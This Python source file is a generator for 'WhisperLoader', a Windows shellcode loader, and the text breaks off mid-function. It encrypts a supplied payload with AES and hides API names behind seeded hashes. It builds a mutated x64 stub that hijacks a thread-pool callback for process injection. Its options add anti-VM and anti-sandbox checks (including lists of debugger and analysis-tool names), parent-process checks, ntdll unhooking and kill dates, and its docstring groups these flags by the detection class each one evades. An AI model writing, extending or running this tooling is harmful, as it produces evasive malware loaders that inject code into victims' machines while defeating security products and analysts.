#!/usr/bin/env python3
"""
whispergen - generate a configured WhisperLoader project from a shellcode .bin.

    python3 tools/whispergen.py --shellcode sc.bin --out dist/hardened --anti-vm --anti-parent --anti-sandbox --unhook-ntdll --sleep-base 3000
    make -C dist/hardened                         # mingw-w64 cross build (msbuild WhisperLoader.sln on Windows)

Reads the fixed sources in WhisperLoader/ and applies the generation transforms: per-build hash algorithm and
seeded API hashes, the AES-256-CBC encrypted payload (a one-byte ret placeholder when --shellcode is omitted), the
compile-time switches, the helper modules (--anti-vm / --anti-parent / --anti-sandbox / --unhook-ntdll / --sleep-base)
and the --rename symbol map.
Writes Generated.h + Generated.c + Makefile + README.generated.md into a copy of the project (--in-place: into this
repo itself, without the project copy). Flags are grouped by the detection class they evade: behaviour /
heuristic / static. Standard library only; --selftest (NIST AES vectors + hash cross-checks) runs before every
generation. The tool never needs the compiler: the emitted Makefile does.
"""

import argparse
import hashlib
import importlib.util
import os
import random
import re
import secrets
import shlex
import shutil
import string
import struct
import subprocess
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

__version__ = "1.2.0"
REPO = Path(__file__).resolve().parents[1]
WL_DIR = REPO / "WhisperLoader"
EMIT_SUFFIXES = (".c", ".h", ".S", ".asm")            # template files --rename may touch
PLACEHOLDER = b"\xC3"                            # --shellcode omitted: a single ret, so the build carries no payload


class Usage(Exception):
    """Bad command line (exit 2)."""


class ScrubError(Exception):
    """PE scrub failure (exit 4)."""


# ---------------------------------------------------------------------------------------------------------------
# Banner (ANSI Shadow): 83 columns, WHISPER (53) + 3-column gap + GEN (27).

BANNER = [
    "██╗    ██╗██╗  ██╗██╗███████╗██████╗ ███████╗██████╗     ██████╗ ███████╗███╗   ██╗",
    "██║    ██║██║  ██║██║██╔════╝██╔══██╗██╔════╝██╔══██╗   ██╔════╝ ██╔════╝████╗  ██║",
    "██║ █╗ ██║███████║██║███████╗██████╔╝█████╗  ██████╔╝   ██║  ███╗█████╗  ██╔██╗ ██║",
    "██║███╗██║██╔══██║██║╚════██║██╔═══╝ ██╔══╝  ██╔══██╗   ██║   ██║██╔══╝  ██║╚██╗██║",
    "╚███╔███╔╝██║  ██║██║███████║██║     ███████╗██║  ██║   ╚██████╔╝███████╗██║ ╚████║",
    " ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝╚══════╝╚═╝     ╚══════╝╚═╝  ╚═╝    ╚═════╝ ╚══════╝╚═╝  ╚═══╝",
]

EPILOG = """\
examples:
  python3 tools/whispergen.py --selftest                                                   # AES NIST vectors + hash cross-checks
  python3 tools/whispergen.py --shellcode sc.bin --out dist/hardened --seed 42 --anti-vm --anti-parent \\
                         --anti-sandbox --unhook-ntdll --sleep-base 3000 --exports Execute --rename
  python3 tools/whispergen.py --shellcode sc.bin --out dist/exe --seed 42 --exe --no-encrypt --hash-algo fnv1a
  python3 tools/whispergen.py --shellcode sc.bin -o dist/console --seed 42 --exe --console                # a console EXE: each of the three roles opens a console window
  python3 tools/whispergen.py --shellcode sc.bin --preset hardened -o dist/hardened-build --build         # + cross build + PE scrub
  python3 tools/whispergen.py --shellcode sc.bin --preset baseline -o dist/baseline                      # the unhardened reference
  python3 tools/whispergen.py --pe dist\\hardened\\WhisperLoader.dll                                      # scrub an already-built PE
  make -C dist/hardened                                                                  # what the generated dir builds with

the payload lands in a RW region that is flipped to RX before it runs: shellcode that writes into its
own code region will fault; there is no RWX fallback.
"""


def banner(color: bool = True) -> str:
    # Drop the GEN half on narrow terminals so the art never wraps; green -> cyan gradient per line.
    lines = BANNER if shutil.get_terminal_size().columns >= 85 else [line[:53].rstrip() for line in BANNER]
    if not color:
        return "\n".join(lines)
    return "\n".join(f"\x1b[38;2;0;{255 - 11 * i};{120 + 27 * i}m{line}\x1b[0m" for i, line in enumerate(lines))


def color_ok(stream) -> bool:
    """True when escape sequences reach the screen as colours. A classic Windows console window prints them as
    text until a program switches their handling on, which is done here; False when that is not possible."""
    if os.name != "nt":
        return True
    import ctypes
    import msvcrt
    kernel32, mode = ctypes.windll.kernel32, ctypes.c_uint32()
    handle = msvcrt.get_osfhandle(stream.fileno())
    return bool(kernel32.GetConsoleMode(handle, ctypes.byref(mode)) and
                kernel32.SetConsoleMode(handle, mode.value | 0x0004))    # ENABLE_VIRTUAL_TERMINAL_PROCESSING


# ---------------------------------------------------------------------------------------------------------------
# Hashes / crypto

_hasher = None


def hasher():
    """The repo's own Crc32bHasher.py (same crc32 + token rules as the hand-maintained defines)."""
    global _hasher
    if _hasher is None:
        spec = importlib.util.spec_from_file_location("Crc32bHasher", WL_DIR / "Crc32bHasher.py")
        _hasher = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(_hasher)
    return _hasher


def crc32b(data: bytes, fold: bool = False) -> int:
    return hasher().crc32b(data, fold)


def to_token(name: str) -> str:
    return hasher().to_token(name)


HASH_ALGS = ("crc32", "djb2", "fnv1a", "jenkins")
HASH_ALG_IDS = {"crc32": 1, "djb2": 2, "fnv1a": 3, "jenkins": 4}     # = WL_HASH_CRC32B / _DJB2 / _FNV1A / _JENKINS


def hash_units(units, alg: str, fold: bool, seed: int) -> int:
    """Mirror of the C WlHashUnits: per-build algorithm over bytes or UTF-16 units, 'A'-'Z' folded to lowercase
    when fold, WL_HASH_SEED XORed into the final value."""
    h = {"crc32": 0xFFFFFFFF, "djb2": 5381, "fnv1a": 2166136261}.get(alg, 0)
    for u in units:
        if fold and 0x41 <= u <= 0x5A:
            u += 0x20
        if alg == "djb2":
            h = (h * 33 + u) & 0xFFFFFFFF
        elif alg == "fnv1a":
            h = ((h ^ u) * 16777619) & 0xFFFFFFFF
        elif alg == "jenkins":                                 # one-at-a-time: no final avalanche until WlHashFinal
            h = (h + u) & 0xFFFFFFFF
            h = (h + (h << 10)) & 0xFFFFFFFF
            h ^= h >> 6
        else:                                                  # CRC-32/ISO-HDLC
            h ^= u
            for _ in range(8):
                h = ((h >> 1) ^ (0xEDB88320 & (0 - (h & 1)))) & 0xFFFFFFFF
    if alg == "jenkins":
        h = (h + (h << 3)) & 0xFFFFFFFF
        h ^= h >> 11
        h = (h + (h << 15)) & 0xFFFFFFFF
    return ((~h & 0xFFFFFFFF) if alg == "crc32" else h) ^ seed


def api_hash(name: str, seed: int, alg: str = "crc32") -> int:
    """HashStringA: export names, one ANSI byte per unit."""
    return hash_units(name.encode(), alg, False, seed)


def name_hash(name: str, seed: int, alg: str = "crc32") -> int:
    """HashIStringW: module / image names, one UTF-16 code unit per unit, case-insensitive."""
    utf16 = name.encode("utf-16-le")
    return hash_units(struct.unpack(f"<{len(utf16) // 2}H", utf16), alg, True, seed)


def _xtime(a):
    return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else a << 1


def _gfmul(a, b):
    p = 0
    while b:
        if b & 1:
            p ^= a
        a = _xtime(a)
        b >>= 1
    return p


def _rotl8(x, n):
    return ((x << n) | (x >> (8 - n))) & 0xFF


def aes_tables():
    """Same construction as WlAesInit in WlCrypto.c: brute-force GF(2^8) inverse, no literal S-box."""
    sbox = [0x63]
    inv = {0x63: 0}
    for x in range(1, 256):
        y = next(y for y in range(1, 256) if _gfmul(x, y) == 1)
        s = y ^ _rotl8(y, 1) ^ _rotl8(y, 2) ^ _rotl8(y, 3) ^ _rotl8(y, 4) ^ 0x63
        sbox.append(s)
        inv[s] = x
    rcon = [0, 1]
    for _ in range(2, 11):
        rcon.append(_xtime(rcon[-1]))
    return sbox, [inv[s] for s in range(256)], rcon


def _expand_key(sbox, rcon, key):
    rk = list(key)
    for i in range(8, 60):
        t = rk[(i - 1) * 4:(i - 1) * 4 + 4]
        if i % 8 == 0:
            t = [sbox[t[1]] ^ rcon[i // 8], sbox[t[2]], sbox[t[3]], sbox[t[0]]]
        elif i % 8 == 4:
            t = [sbox[b] for b in t]
        rk += [rk[(i - 8) * 4 + j] ^ t[j] for j in range(4)]
    return rk


def _encrypt_block(sbox, rk, s):
    s = [s[i] ^ rk[i] for i in range(16)]
    for r in range(1, 15):
        s = [sbox[b] for b in s]
        t = [s[i + 4 * ((c + i) & 3)] for c in range(4) for i in range(4)]        # ShiftRows
        if r != 14:                                                                # MixColumns
            for c in range(4):
                a0, a1, a2, a3 = t[4 * c:4 * c + 4]
                t[4 * c:4 * c + 4] = [_xtime(a0) ^ _xtime(a1) ^ a1 ^ a2 ^ a3,
                                     a0 ^ _xtime(a1) ^ _xtime(a2) ^ a2 ^ a3,
                                     a0 ^ a1 ^ _xtime(a2) ^ _xtime(a3) ^ a3,
                                     _xtime(a0) ^ a0 ^ a1 ^ a2 ^ _xtime(a3)]
        s = [t[i] ^ rk[16 * r + i] for i in range(16)]
    return s


def aes256_cbc_encrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    if not data or len(data) % 16:
        raise ValueError("AES-CBC input must be a non-empty multiple of 16 bytes")
    sbox, _, rcon = aes_tables()
    rk = _expand_key(sbox, rcon, key)
    prev, out = list(iv), bytearray()
    for i in range(0, len(data), 16):
        prev = _encrypt_block(sbox, rk, [data[i + j] ^ prev[j] for j in range(16)])
        out += bytes(prev)
    return bytes(out)


def selftest() -> tuple:
    """Known answers for everything a build depends on. Returns (ok, report lines)."""
    import zlib

    results = []

    def check(name, ok):
        results.append(f"{'PASS' if ok else 'FAIL'} {name}")
        return ok

    # AES-256-CBC: NIST SP 800-38A F.2.5 (CBCAES256.encrypt, four blocks) and FIPS-197 C.3
    key = bytes.fromhex("603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4")
    pt = bytes.fromhex("6bc1bee22e409f96e93d7e117393172aae2d8a571e03ac9c9eb76fac45af8e51"
                       "30c81c46a35ce411e5fbc1191a0a52eff69f2445df4f9b17ad2b417be66c3710")
    ct = bytes.fromhex("f58c4c04d6e5f1ba779eabfb5f7bfbd69cfc4e967edb808d679f777bc6702c7d"
                       "39f23369a9d9bacfa530e26304231461b2eb05e2c39be9fcda6c19078c6a9d1b")
    check("AES-256-CBC  NIST SP 800-38A F.2.5 (4 blocks)", aes256_cbc_encrypt(key, bytes(range(16)), pt) == ct)
    key = bytes(range(32))
    check("AES-256-CBC  FIPS-197 C.3 (zero IV)",
          aes256_cbc_encrypt(key, bytes(16), bytes.fromhex("00112233445566778899aabbccddeeff")).hex()
          == "8ea2b7ca516745bfeafc49904b496089")
    try:
        aes256_cbc_encrypt(key, bytes(16), b"\x00" * 15)
        check("AES-256-CBC  rejects non-block input", False)
    except ValueError:
        check("AES-256-CBC  rejects non-block input", True)
    # SHA-256 (key derivation), FIPS 180-4
    h2 = hashlib.sha256(b"a")
    h2.update(b"bc")                                           # the child-message key path hashes in two parts
    check("SHA-256      FIPS 180-4 ('abc', one-part == two-part)", hashlib.sha256(b"abc").hexdigest()
          == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad" == h2.hexdigest())
    # hash algorithms: CRC against zlib (independent), the others against published vectors
    check("crc32        zlib.crc32 cross-check", all(hash_units(n.encode(), "crc32", False, 0) == zlib.crc32(n.encode()) & 0xFFFFFFFF
                                                for n in ("NtClose", "", "ntdll.dll", "TpAllocIoCompletion")))
    check("djb2         'hello' -> 261238937", hash_units(b"hello", "djb2", False, 0) == 261238937)
    check("fnv1a        '' / 'a' / 'foobar' -> 811c9dc5 / e40c292c / bf9cf968",
          [hash_units(s, "fnv1a", False, 0) for s in (b"", b"a", b"foobar")] == [0x811C9DC5, 0xE40C292C, 0xBF9CF968])
    check("jenkins      'The quick brown fox...' -> 519e91f5",
          hash_units(b"The quick brown fox jumps over the lazy dog", "jenkins", False, 0) == 0x519E91F5)
    check("crc32b       repo Crc32bHasher.py -> 97FD2398", crc32b(b"NtQuerySystemInformation") == 0x97FD2398)
    ok = all(r.startswith("PASS") for r in results)
    return ok, results


# ---------------------------------------------------------------------------------------------------------------
# Restore stub (x64). Puts the original TP_DIRECT.Callback back, then falls through into the payload.
#
#   [data_off]      8 zero bytes: original Callback value (patched by EmitRestoreStub)
#   [entry_off]     push rA ; push rB
#                   lea rA,[rip+d32]  (or mov rA,[rip+d32]) ; [mov rA,[rA]]
#                   mov rB, imm64      ; &TP_DIRECT.Callback (imm64 at imm64_off, patched by EmitRestoreStub)
#                   mov [rB], rA
#                   pop rB ; pop rA
# With --no-stub-mutate the original fixed 0x23-byte layout (rax/rcx, lea) is emitted instead.

ORIGINAL_STUB = bytes([0] * 8 + [0x50, 0x51, 0x48, 0x8D, 0x05, 0xEF, 0xFF, 0xFF, 0xFF, 0x48, 0x8B, 0x00, 0x48, 0xB9]
                      + [0] * 8 + [0x48, 0x89, 0x01, 0x59, 0x58])
REG_PAIRS = [(0, 1), (0, 2), (1, 2), (2, 1), (1, 0), (2, 0), (0, 8), (0, 9), (8, 0), (9, 0)]  # rax rcx rdx r8 r9
PADS = [b"", b"\x90", b"\x66\x90", b"\x48\x90", b"\x90\x90"]


def build_stub(rng: random.Random, mutate: bool, payload_len: int) -> dict:
    if not mutate:
        return dict(bytes=ORIGINAL_STUB, data_off=0, entry_off=8, imm64_off=0x16, rip_off=13, ra=0, rb=1,
                    tail_pad=(payload_len + 0x23 + 8) & 1)

    stub = bytearray(b"\x90" * rng.randrange(0, 16))
    data_off = len(stub)
    stub += b"\x00" * 8

    def pad():
        stub.extend(rng.choice(PADS))

    ra, rb = rng.choice(REG_PAIRS)
    rex = lambda r: b"\x41" if r >= 8 else b""
    push = lambda r: stub.extend(rex(r) + bytes([0x50 + (r & 7)]))
    pop = lambda r: stub.extend(rex(r) + bytes([0x58 + (r & 7)]))

    pad()
    entry_off = len(stub)
    push(ra)
    pad()
    push(rb)
    pad()
    use_lea = rng.random() < 0.5
    stub.extend(bytes([0x48 | (0x04 if ra >= 8 else 0), 0x8D if use_lea else 0x8B, 0x05 | ((ra & 7) << 3)]))
    rip_off = len(stub)
    stub.extend(b"\x00\x00\x00\x00")
    stub[rip_off:rip_off + 4] = struct.pack("<i", data_off - len(stub))          # RIP = address of the next instruction
    pad()
    if use_lea:                                                                   # lea: load the slot in a second step
        stub.extend(bytes([0x48 | (((ra >> 3) & 1) << 2) | ((ra >> 3) & 1), 0x8B, ((ra & 7) << 3) | (ra & 7)]))
        pad()
    stub.extend(bytes([0x48 | ((rb >> 3) & 1), 0xB8 + (rb & 7)]))
    imm64_off = len(stub)
    stub.extend(b"\x00" * 8)
    pad()
    stub.extend(bytes([0x48 | (((ra >> 3) & 1) << 2) | ((rb >> 3) & 1), 0x89, ((ra & 7) << 3) | (rb & 7)]))
    pad()
    pop(rb)
    pad()
    pop(ra)

    tail_pad = rng.randrange(0, 64)
    while (len(stub) + payload_len + tail_pad + 8) & 1:                           # wrapped size must stay even (TNC chunks)
        tail_pad += 1
    return dict(bytes=bytes(stub), data_off=data_off, entry_off=entry_off, imm64_off=imm64_off, rip_off=rip_off,
                ra=ra, rb=rb, tail_pad=tail_pad)


# ---------------------------------------------------------------------------------------------------------------
# Generated.h / Generated.c

API_NAMES = [  # fold=False, resolved through GetProcAddressH - original order, then the Win32-free additions
    "NtQuerySystemInformation", "NtOpenProcess", "NtQueryInformationProcess", "NtClose", "NtOpenThread",
    "NtQueryVirtualMemory", "NtAllocateVirtualMemory", "RtlFillMemory", "RtlMoveMemory", "NtQueueApcThread",
    "NtProtectVirtualMemory", "NtCreateUserProcess", "RtlCreateProcessParametersEx", "RtlDestroyProcessParameters",
    "NtAlertThread", "NtSetInformationThread", "NtReadVirtualMemory", "GetThreadDescription", "NtCreateEvent",
    "NtDuplicateObject", "NtWaitForSingleObject", "NtSetEvent", "NtQueryInformationThread", "NtSetIoCompletion",
    "NtQueryInformationWorkerFactory", "NtCreateNamedPipeFile", "NtCreateJobObject", "NtAlpcCreatePort",
    "TpAllocIoCompletion", "TpAllocAlpcCompletion", "TpAllocJobNotification", "TpReleaseIoCompletion",
    "TpReleaseAlpcCompletion", "TpReleaseJobNotification",
    "NtFreeVirtualMemory", "NtDelayExecution", "RtlFreeHeap", "NtGetContextThread", "NtOpenFile",
    "NtQueryVolumeInformationFile", "NtCreateThreadEx", "NtOpenSymbolicLinkObject", "NtQuerySymbolicLinkObject",
    # --unhook-ntdll: the four syscalls the module resolves locally, before InitializeFunctionsGlobal
    "NtCreateFile", "NtCreateSection", "NtMapViewOfSection", "NtUnmapViewOfSection",
    # handle-table object type indexes: TpWorkerFactory / IoCompletion are created once and read back (WlQueryTypeIndexes)
    "NtCreateIoCompletion", "NtCreateWorkerFactory",
    # --interactive: app container flag and integrity level of a candidate (WlCanShowUi)
    "NtOpenProcessToken", "NtQueryInformationToken",
]
MODULE_NAMES = ["ntdll.dll", "kernel32.dll"]  # fold=True
TOOL_NAMES = [  # analysis tools: their presence aborts the injection when --anti-sandbox is on
    "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe", "x64dbg.exe", "x32dbg.exe", "ollydbg.exe",
    "ida.exe", "ida64.exe", "idag.exe", "idag64.exe", "wireshark.exe", "fiddler.exe", "httpdebugger.exe",
    "tcpview.exe", "autoruns.exe", "processhacker.exe", "systeminformer.exe", "pestudio.exe", "die.exe", "dnspy.exe",
]
USER_NAMES = ["john", "doe", "john-doe", "sandbox", "malware", "virus", "analysis", "analyst", "cuckoo", "currentuser"]
VM_VENDOR_STRINGS = ["VMware", "VirtualBox", "VBOX", "QEMU", "Xen", "Bochs", "Parallels", "Virtual Machine", "SeaBIOS"]
HV_VENDOR_STRINGS = [  # CPUID leaf 0x40000000 -> EBX ECX EDX (12 bytes): hypervisor vendor signatures
    b"KVMKVMKVM\x00\x00\x00", b"VMwareVMware", b"VBoxVBoxVBox", b"XenVMMXenVMM", b"XenXenXenVMM",
    b"Microsoft Hv", b"prl hyperv  ", b"BHyVE BHyVE ", b"TCGTCGTCGTCG",
]
DEFAULT_PARENTS = ["explorer.exe"]
ORIGINAL_CANDIDATES = [0xDDDD0000, 0x10000000, 0x21000000, 0x32000000, 0x43000000, 0x50000000, 0x41000000, 0x42000000,
                       0x40000000, 0x22000000, 0x54000000, 0x65000000, 0x76000000, 0x60000000, 0x70000000, 0x00020000,
                       0x00100000, 0x01000000, 0xCCCC0000]

FILETIME_EPOCH = datetime(1601, 1, 1, tzinfo=timezone.utc)


def _cbytes(data: bytes, per_line: int = 16, fmt: str = "0x{:02X}") -> str:
    return ",\n".join("    " + ", ".join(fmt.format(b) for b in data[i:i + per_line]) for i in range(0, len(data), per_line))


def render_header(d: dict) -> str:
    target_count, exclude_count = len(d["targets"]), len(d["excludes"])
    sleep, chunk, flip = d["sleep_ms"], d["chunk_delay_ms"], d["flip_delay_ms"]
    L = [
        "// Generated by whispergen.py - do not edit (regenerate with the same flags and --seed)",
        "#pragma once",
        "",
        f"#define WL_DEBUG                {d['debug']}            /* 0|1 */",
        f"#define WL_ENCRYPT              {d['encrypt']}            /* 1: AES-256-CBC payload (--no-encrypt: 0, raw bytes) */",
        f"#define WL_HASH_ALG             {HASH_ALG_IDS[d['hash_alg']]}            /* 1 = crc32, 2 = djb2, 3 = fnv1a, 4 = jenkins (WlCrypto.c) */",
        f"#define WL_HASH_SEED             0x{d['hash_seed']:08X}   /* XORed into every API/module/name hash */",
    ]
    L += [f"#define WLH_{to_token(n):<36} 0x{h:08X}" for n, h in d["api_hashes"]]
    L += [f"#define WLH_{to_token(n):<36} 0x{h:08X}" for n, h in d["module_hashes"]]
    L += [
        "",
        "// Build switches (the template's former compile-time configuration)",
        f"#define SPAWN_HARDENED_CHILDREN {d['harden_children']}            /* 1: children get the hardened mitigation policy (--no-harden: 0) */",
        f"#define TNC_WAIT_TIMEOUT_MS     {d['tnc_timeout_ms']}            /* --timeout: ceiling per TNC chunk, and the Flipper's wait for the patch APC (ms) */",
        f"#define WL_AUTOSTART            {d['autostart']}            /* 1: DllMain starts the pipeline without an export call (DLL only) */",
        "",
        "// Payload",
        f"#define WL_PAYLOAD_LEN          {d['payload_len']}            /* plaintext .bin length, >= 1 */",
        f"#define WL_ENC_LEN              {d['enc_len']}            /* WL_PAYLOAD_LEN rounded up to 16 (== it when WL_ENCRYPT is 0) */",
        f"#define WL_PAYLOAD_CRC          0x{d['payload_crc']:08X}   /* WlCrc32b(plaintext), unseeded */",
        f"#define WL_CONTEXT_KEYED        {d['context_keyed']}            /* 1: key = SHA256(secret || UTF16LE(UPPER(target base image name))) */",
        f"#define WL_STR_MASK             0x{d['str_mask']:02X}          /* XOR mask of the generated string blobs */",
        "",
        "// Behaviour",
        f"#define WL_TARGET_COUNT         {target_count}",
        f"#define WL_EXCLUDE_COUNT        {exclude_count}",
        f"#define WL_INTERACTIVE          {d['interactive']}            /* --interactive: own logon session, no app container, medium integrity */",
        f"#define WL_SLEEP_MS_MIN         {sleep[0]}",
        f"#define WL_SLEEP_MS_MAX         {sleep[1]}",
        f"#define WL_SLEEP_BASE_MS        {d['sleep_base_ms']}            /* --sleep-base: jittered sleeps of base..1.5*base (0 = off) */",
        f"#define WL_CHUNK_DELAY_MS_MIN   {chunk[0]}",
        f"#define WL_CHUNK_DELAY_MS_MAX   {chunk[1]}",
        f"#define WL_FLIP_DELAY_MS_MIN    {flip[0]}",
        f"#define WL_FLIP_DELAY_MS_MAX    {flip[1]}",
        f"#define WL_OS_BUILD_MIN         {d['os_build'][0]}            /* 0 = off */",
        f"#define WL_OS_BUILD_MAX         {d['os_build'][1]}",
        f"#define WL_NOTBEFORE_FT         0x{d['notbefore_ft']:016X}ull        /* FILETIME, 0 = off */",
        f"#define WL_KILLDATE_FT          0x{d['killdate_ft']:016X}ull",
        f"#define WL_WIPE_HEADERS         {d['wipe_headers']}",
        f"#define WL_PAGE_ORDER_RANDOM    {d['page_order_random']}",
        f"#define WL_CHUNK_RANDOM         {d['chunk_random']}",
        f"#define WL_ALLOC_CANDIDATE_COUNT {len(d['candidates'])}",
        "",
        "// Heuristic",
        f"#define WL_NO_VM                {d['no_vm']}            /* --anti-vm: exit on the CPUID hypervisor bit / vendor string or a SMBIOS VM string */",
        f"#define WL_VM_VENDOR_COUNT      {len(VM_VENDOR_STRINGS)}",
        f"#define WL_HV_VENDOR_COUNT      {len(HV_VENDOR_STRINGS)}",
        f"#define WL_ANTI_PARENT          {d['anti_parent']}            /* --anti-parent: exit unless the parent image is one of the WL_PARENT_HASHES */",
        f"#define WL_PARENT_COUNT         {len(d['parents'])}",
        f"#define WL_UNHOOK_NTDLL         {d['unhook_ntdll']}            /* --unhook-ntdll: fresh-copy .text over the mapped ntdll before any resolution */",
        f"#define WL_SANDBOX_CHECKS       {d['anti_sandbox']}            /* --anti-sandbox: anti-debug + process / RAM / uptime floors, tool and user names */",
        f"#define WL_MIN_UPTIME_MIN       {d['min_uptime']}",
        f"#define WL_MIN_CPUS             {d['min_cpus']}",
        f"#define WL_MIN_RAM_GB           {d['min_ram_gb']}",
        f"#define WL_MIN_DISK_GB          {d['min_disk_gb']}",
        f"#define WL_MIN_PROCESS_COUNT    {d['min_procs']}",
        f"#define WL_TOOL_HASH_COUNT      {len(TOOL_NAMES)}",
        f"#define WL_USER_HASH_COUNT      {len(USER_NAMES)}",
        "",
        "// Static",
        f"#define WL_ROLE_WRITER          0x{d['role_writer']:08X}   /* distinct random u32 per build */",
        f"#define WL_ROLE_FLIPPER         0x{d['role_flipper']:08X}",
        f"#define WL_IS_DLL               {d['is_dll']}            /* 0: wmain EXE; 1: the WL_EXPORT_LIST exports, children run as rundll32.exe \"<dll>,<export>\" */",
        f"#define WL_EXPORT_COUNT        {len(d['exports'])}",
        f"#define WL_EXPORT_LIST(X)      " + " ".join(f"X({e})" for e in d["exports"]) + "   /* user-named exports, each enters the injection pipeline (DLL only) */",
        f"#define WL_EXPORT_FIRST_STR    L\"{d['exports'][0] if d['exports'] else ''}\"",
        f"#define WL_RUNDLL32_HASH        0x{d['rundll32_hash']:08X}   /* HashIStringW(L\"rundll32.exe\") */",
        f"#define WL_STUB_SIZE            {d['stub_size']}",
        f"#define WL_STUB_DATA_OFFSET     {d['stub_data_off']}            /* 8-byte original-callback slot */",
        f"#define WL_STUB_ENTRY_OFFSET    {d['stub_entry_off']}            /* first push; value planted into TP_DIRECT.Callback */",
        f"#define WL_STUB_IMM64_OFFSET    {d['stub_imm64_off']}            /* imm64 inside `mov rB, imm64` */",
        f"#define WL_TAIL_PAD             {d['tail_pad']}            /* filler between payload and the 8-byte entry pointer */",
        f"#define WL_VM_VENDOR_BYTES      {len(d['vm_vendor_blob'])}",
        "extern const UINT32     WL_TARGET_HASHES[];  extern const UINT32 WL_EXCLUDE_HASHES[];",
        "extern const UINT32     WL_TOOL_HASHES[];    extern const UINT32 WL_USER_HASHES[];",
        "extern const UINT32     WL_PARENT_HASHES[];  extern const UINT32 WL_HV_VENDOR_HASHES[];",
        "extern const ULONG_PTR  WL_ALLOC_CANDIDATES[];",
        "extern const UCHAR      g_WlSecret[32];       extern const UCHAR g_WlMask[32];",
        "extern const UCHAR      g_WlIv[16];           extern const UCHAR g_WlMsgIv[16];",
        "extern const UCHAR      g_WlEncPayload[];     /* WL_ENC_LEN bytes */",
        "extern const UCHAR      g_WlVmVendors[];      /* WL_VM_VENDOR_BYTES, XOR WL_STR_MASK, NUL separated */",
        "extern const UCHAR      g_RestoreStubTemplate[];  /* WL_STUB_SIZE bytes */",
    ]
    return "\n".join(L) + "\n"


def render_source(d: dict) -> str:
    L = [
        "// Generated by whispergen.py - do not edit (regenerate with the same flags and --seed)",
        "#include <windows.h>",
        '#include "Generated.h"',
        "",
        "#if defined(_MSC_VER)",
        '#pragma section(".text")',
        "#define WL_TEXT                 __declspec(allocate(\".text\"))",
        "#else",
        "#define WL_TEXT                 __attribute__((section(\".text\"), used))",
        "#endif",
    ]

    def text_array(decl, data):
        return f"{decl} =\n{{\n{_cbytes(data)}\n}};\n"

    def u32_array(decl, values):
        body = ",\n".join("    " + ", ".join(f"0x{v:08X}" for v in values[i:i + 4]) for i in range(0, len(values), 4))
        return f"{decl} =\n{{\n{body}\n}};\n"

    def u64_array(decl, values):
        body = ",\n".join("    " + ", ".join(f"0x{v:016X}" for v in values[i:i + 2]) for i in range(0, len(values), 2))
        return f"{decl} =\n{{\n{body}\n}};\n"

    seed = d["hash_seed"]
    # Byte arrays live in .text next to the code (no .rdata payload blob); hash/candidate lists are plain const data.
    L.append(text_array('WL_TEXT const UCHAR g_WlSecret[32]', d["shares"]))
    L.append(text_array('WL_TEXT const UCHAR g_WlMask[32]', d["mask"]))
    L.append(text_array('WL_TEXT const UCHAR g_WlIv[16]', d["iv"]))
    L.append(text_array('WL_TEXT const UCHAR g_WlMsgIv[16]', d["msg_iv"]))
    L.append(text_array('WL_TEXT const UCHAR g_WlEncPayload[WL_ENC_LEN]', d["enc_payload"]))
    L.append(text_array('WL_TEXT const UCHAR g_WlVmVendors[WL_VM_VENDOR_BYTES]', d["vm_vendor_blob"]))
    L.append(text_array('WL_TEXT const UCHAR g_RestoreStubTemplate[WL_STUB_SIZE]', d["stub"]["bytes"]))
    L.append(u64_array(f"const ULONG_PTR WL_ALLOC_CANDIDATES[{len(d['candidates'])}]", d["candidates"]))
    L.append(u32_array(f"const UINT32 WL_TARGET_HASHES[{max(1, len(d['targets']))}]", [name_hash(n, seed, d["hash_alg"]) for n in d["targets"]] or [0]))
    L.append(u32_array(f"const UINT32 WL_EXCLUDE_HASHES[{max(1, len(d['excludes']))}]", [name_hash(n, seed, d["hash_alg"]) for n in d["excludes"]] or [0]))
    L.append(u32_array(f"const UINT32 WL_TOOL_HASHES[{len(TOOL_NAMES)}]", [name_hash(n, seed, d["hash_alg"]) for n in TOOL_NAMES]))
    L.append(u32_array(f"const UINT32 WL_USER_HASHES[{len(USER_NAMES)}]", [name_hash(n, seed, d["hash_alg"]) for n in USER_NAMES]))
    L.append(u32_array(f"const UINT32 WL_PARENT_HASHES[{max(1, len(d['parents']))}]", [name_hash(n, seed, d["hash_alg"]) for n in d["parents"]] or [0]))
    # CPUID vendor strings are compared as raw 12-byte blobs, not names: fixed CRC-32 values, independent of the build
    L.append(u32_array(f"const UINT32 WL_HV_VENDOR_HASHES[{len(HV_VENDOR_STRINGS)}]", [crc32b(v) for v in HV_VENDOR_STRINGS]))
    return "\n".join(L)


# ---------------------------------------------------------------------------------------------------------------
# --rename: seeded per-build renaming of the template's own top-level symbols

RENAME_SKIP = re.compile(r"^(?:extern|typedef|#|enum|struct|union|namespace|using|__cplusplus)\b")
RENAME_FUNC = re.compile(r"^(?:(?:static|__forceinline|__inline|inline)\s+|__declspec\([^)]*\)\s+)*(?:[A-Za-z_]\w*\s+)+\**\s*"
                         r"(?:(?:NTAPI|WINAPI|CALLBACK)\s+)?\**\s*([A-Za-z_]\w*)\s*\(")
RENAME_EXEMPT = {"wmain", "DllMain", "WL_EXPORT_LIST", "WL_EXPORT_ENTRY"}     # entry points and the export generator


RENAME_ASM_LABEL = re.compile(r"^\s*(?:([A-Za-z_]\w*):|\.globl\s+([A-Za-z_]\w*)|([A-Za-z_]\w*)\s+(?:PROC\b|DB\b|DW\b|DD\b|DQ\b))", re.M)


def _declarators(line: str) -> list:
    """Names declared by a file-scope definition: identifiers directly followed by [ , or the end of the
    declaration (type words are followed by another identifier or '*')."""
    toks = [m.group(0) for m in re.finditer(r"[A-Za-z_]\w*|\S", re.split(r"[=;{]", line, maxsplit=1)[0])]
    return [t for i, t in enumerate(toks) if re.match(r"[A-Za-z_]", t) and (i + 1 == len(toks) or toks[i + 1] in ("[", ","))]


def _is_global(line: str) -> bool:
    """A file-scope object definition at column 0: `static` / `const` / `WL_TEXT const` or one of the shared
    globals' types, no comment, string or parenthesis on the line, ending in ; = { or , (continuation)."""
    if not re.match(r"^(?:(?:static|const|WL_TEXT)\s+|(?:API_IMPORTS|NT_SYSCALLS|TP_INJECT_TARGET|HMODULE)\s+)", line):
        return False
